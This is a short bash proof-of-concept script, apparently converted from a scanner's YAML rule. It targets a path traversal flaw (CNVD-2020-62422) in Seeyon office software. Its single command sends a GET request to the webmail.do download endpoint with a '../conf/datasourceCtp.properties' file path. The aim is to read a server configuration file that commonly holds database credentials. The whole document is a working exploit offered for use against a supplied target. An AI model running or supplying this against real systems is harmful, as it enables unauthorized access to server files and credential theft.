#!/bin/bash
# Converted from pocs\seeyon-cnvd-2020-62422-readfile.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/seeyon/webmail.do?method=doDownloadAtt&filename=index.jsp&filePath=../conf/datasourceCtp.properties"
